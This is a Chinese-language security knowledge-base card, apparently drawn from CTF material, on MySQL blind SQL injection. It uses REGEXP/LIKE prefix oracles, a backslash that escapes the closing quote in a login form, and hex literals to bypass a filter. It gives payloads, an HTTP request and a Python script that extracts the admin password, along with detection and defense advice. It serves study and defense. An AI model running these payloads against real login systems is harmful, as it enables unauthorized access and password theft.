---
id: web-generic-sqli-regexp-like-prefix-blind-backslash-escape-hex-login
title: REGEXP/LIKE 前缀匹配盲注 + 反斜杠逃逸单引号 + hex 正则注出登录口令
type: scenario
domain: web
path: web/generic/sqli
technique: regexp-like-prefix-blind-backslash-quote-escape-hex-regex
tags:
- sqli
- mysql
- blind
- regexp
- like
- boolean
- waf-bypass
- quote-escape
- backslash
- hex
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-22'
verification:
  verified_by: verifier-V998
  verified_at: '2026-11-22T00:14:16+08:00'
  notes: 已对照原文及8张图核对：regexp 1/0 与 password regexp ^ad 命中 admin、union select database() regexp ^s、Less-8 like s% 与脚本跑出 security、Burp username=admin反斜杠&password=or 1# 响应含 needs to be stronger、最终脚本输出口令均与图文一致；REGEXP/LIKE 前缀 oracle、反斜杠逃逸、hex 规避引号、binary 大小写敏感的表述与原文相符。dedup_review 对比成立：exp710 卡为报错差分且 regexp 被禁，division-null/true-and-like 卡分别为除零与 LIKE 前缀，非同一利用链。原文为 CTF 通用技巧，未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-regexp-like-prefix-blind-backslash-escape-hex-login/
draft: false
kb_aliases:
- REGEXP 注入
- LIKE 注入
- 盲注值正则表达式攻击
- SQL 语句逃逸单引号
- admin 反斜杠转义
- regexp binary 0x
---

## 一句话结论

当 `=`、`in`、`like` 等比较符被过滤时，`REGEXP`/`LIKE` 可以充当布尔盲注 oracle：`(select ...) regexp '^前缀'` 或 `... like '前缀%'` 命中返回 1、否则 0，逐字符推进即可注出库名/表名/字段/数据；在某题中，单引号、`union`/`select`、`=` 与 `like` 全被禁，但反斜杠可用——在用户名填 `admin\` 让闭合单引号被转义，`and password=` 并入 username 字符串，password 参数里的 `or password regexp binary 0x<hex>#` 逃逸为 SQL，用十六进制规避引号过滤、`binary` 保证大小写敏感，按响应中的页面标记逐字符注出管理员口令并登录拿 flag。

## 原理

- **REGEXP 布尔 oracle**：MySQL 的 `regexp` 运算符做正则匹配，结果为 1/0。`select (select username from users where id=1) regexp '^a'` 在首字符为 a 时返回 1，否则 0；也可直接替代 WHERE 里的等号：`select * from users where password regexp '^ad'`。`^` 被过滤时可改用 `$` 从串尾向前匹配（`... regexp 'y$'`）。联合查询中同样可用：`1 union select 1,database() regexp '^s',3--+`。
- **LIKE 布尔/长度 oracle**：`%` 匹配任意长度字符串，`_` 匹配单个字符。`like 's%'` 判断首字符、`like 'se%'` 判断前两位、`like '%se%'` 判断包含、`like '_____'` 判断长度是否为 5、`like 's____'` 在限定长度下判断首字符。与 regexp 一样，命中与否构成可逐字符推进的布尔信号。
- **为什么可作盲注 oracle**：布尔盲注只需要一位真/假信息；正则/通配符本身不返回数据，只返回「是否匹配」，正好满足。对每个位置枚举字符集，把已知前缀 + 猜测字符拼成正则/模式，命中即确定该字符，逐位得到完整字符串；库、表、列、数据均可套用同一模板。
- **反斜杠逃逸单引号**：登录 SQL 形如 `select ... where username='$user' and password='$pwd'`。用户名为 `admin\` 时，拼接后为 `username='admin\' and password='...'`：`\'` 被 MySQL 当作转义的单引号，username 字符串一直延续到 password 参数开头，`and password=` 失去语法作用。此时 password 参数内容（如 `or 1#`）落在字符串外，成为 SQL 表达式；`#` 注释掉尾部，实现注入。前提是反斜杠没有被过滤/转义（`addslashes` 之后再无二次处理、magic quotes 关闭、过滤黑名单漏掉 `\`）。
- **hex 与 binary**：引号被禁无法写 `'^a'`，改用十六进制字面量 `0x5e61`——在字符串上下文中 MySQL 会把它当字符串，等价于 `'^a'`，绕过引号黑名单；`regexp binary 0x...` 的 `binary` 让比较按大小写敏感进行（登录口令校验通常区分大小写，普通比较会因排序规则不敏感而误判）。
- **响应判定**：题目在条件为真时页面包含固定标记（本例为 `needs to be stronger`），条件为假时页面不同，构成布尔 oracle。

## 触发条件

- 存在字符串上下文的 SQL 注入（如登录框），且闭合引号可被用户输入末尾的反斜杠转义、反斜杠未被过滤或二次转义；
- WAF/黑名单过滤了 `=`、`like`、引号、`union`/`select` 等，但遗留 `regexp`、`binary`、`0x`、`#` 或注释符；
- 目标为 MySQL（`regexp`、`binary`、十六进制字面量行为一致）；
- 真/假条件对应可区分的响应（固定文案、状态码、长度）。

## 利用步骤

1. fuzz 过滤规则：确认单/双引号、`union`、`select`、`=`、`like` 被拦，反斜杠、`regexp`、`binary`、`#` 可用。
2. 验证语句逃逸：`username=admin\`、`password=or 1#`，若登录逻辑报错/页面变化，说明 password 已进入 SQL 表达式。
3. 选取 oracle：用 `password regexp binary 0x<hex>` 判断 password 列当前前缀；hex 为 `0x` + 正则串（含 `^` 与已猜前缀）每字符十六进制。
4. 写脚本逐字符枚举（字符集用字母+数字），命中则追加；`#` 注释掉原 SQL 尾部。
5. 注出完整口令后用恢复出的口令正常登录，取得后台权限/flag。
6. 通用库表枚举同样可用：`' or (select table_name from information_schema.tables where table_schema=database() limit 0,1) regexp '^<hex>'--+`，LIKE 版把 `regexp '^x'` 换成 `like 'x%'`。

## PoC

基础 oracle（MySQL）：

```sql
select (select username from users where id=1) regexp '^a';   -- 1
select * from users where password regexp '^ad';              -- 匹配则返回行
1 union select 1,database() regexp '^s',3--+                  -- 联合查询中返回 1/0
' or database() like 's%'--+                                  -- LIKE 版首字符判断
' or database() like '________'--+                            -- 长度=8
```

逃逸与盲注（原文验证链）：

```http
POST /
Content-Type: application/x-www-form-urlencoded

username=admin\&password=or 1#
```

```text
# 语句逃逸后 password 参数成为表达式；regexp binary + hex 前缀逐字符猜解：
username=admin\&password=or password regexp binary 0x5e61#
# 0x5e61 = "^a"；命中时响应含 "needs to be stronger"
```

```python
import requests
def str2hex(s):
    return '0x' + ''.join(hex(ord(c))[2:] for c in s)

payload = 'or password regexp binary {}#'
name = ''
for i in range(1, 40):
    for j in 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789':
        r = requests.post(url, data={'username': 'admin\\', 'password': payload.format(str2hex('^' + name + j))})
        if 'needs to be' in r.text:
            name += j
            print(j, end='')
            break
```

## 变体与关联

- 关联：同属「反斜杠吞引号 + 登录框表达式注入」家族但 oracle 不同的卡：[[web-generic-sqli-mysql-exp-710-boolean-oracle]]（用 `exp(710-(cond))` 溢出与否做 error/fail 差分，且 `regexp` 被禁）、[[web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii]]（单反斜杠 + 大小写敏感黑名单 + ASCII 盲注）、[[web-generic-sqli-login-quote-escape-tab-substr-from-for-ascii-blind]]（反斜杠吞引号 + `%09` + `substr(...from...for)`）。
- 关联：LIKE 前缀盲注的更多形态见 [[web-generic-sqli-true-and-like-prefix-blind-no-digits]]、[[web-generic-sqli-division-null-boolean-oracle-like-binary]]、[[web-generic-sqli-mssql-waitfor-quote-reuse-like-length-limit]]；`like` 优先级/万能列见 [[web-generic-sqli-mysql-like-precedence-boolean-universal-column-oracle]]。
- 变体：`^` 被过滤改用 `$` 后缀匹配；`regexp` 被过滤改用 LIKE `%`/`_`；引号被过滤用 hex `0x...`；空格被过滤用 `/**/`、`%09`、`chr(0x0c)`；大小写敏感场景始终加 `binary`。
- 边界：反斜杠被过滤/二次转义、使用参数化查询（语句逃逸失效）、`regexp` 与十六进制字面量均被拦截、或真假响应不可区分时，本链失效。

## 检测与防御

- 检测：登录参数以 `\` 结尾、password 等字段出现 `regexp binary 0x`/`rlike binary 0x` 长十六进制串与递增前缀；同一 IP 高频登录请求且响应内容呈规律的真/假交替；SQL 日志出现 `username='admin\' and password='` 形态的畸形语句。
- 防御：全站参数化查询/预编译；对用户输入中的反斜杠与引号做正确转义并避免二次拼接；统一登录失败响应（文案/状态/长度一致）；WAF 覆盖 `regexp`/`rlike`/`binary`/`0x` 长串组合与反斜杠结尾账号；数据库账号最小权限、关闭不必要的正则匹配能力。
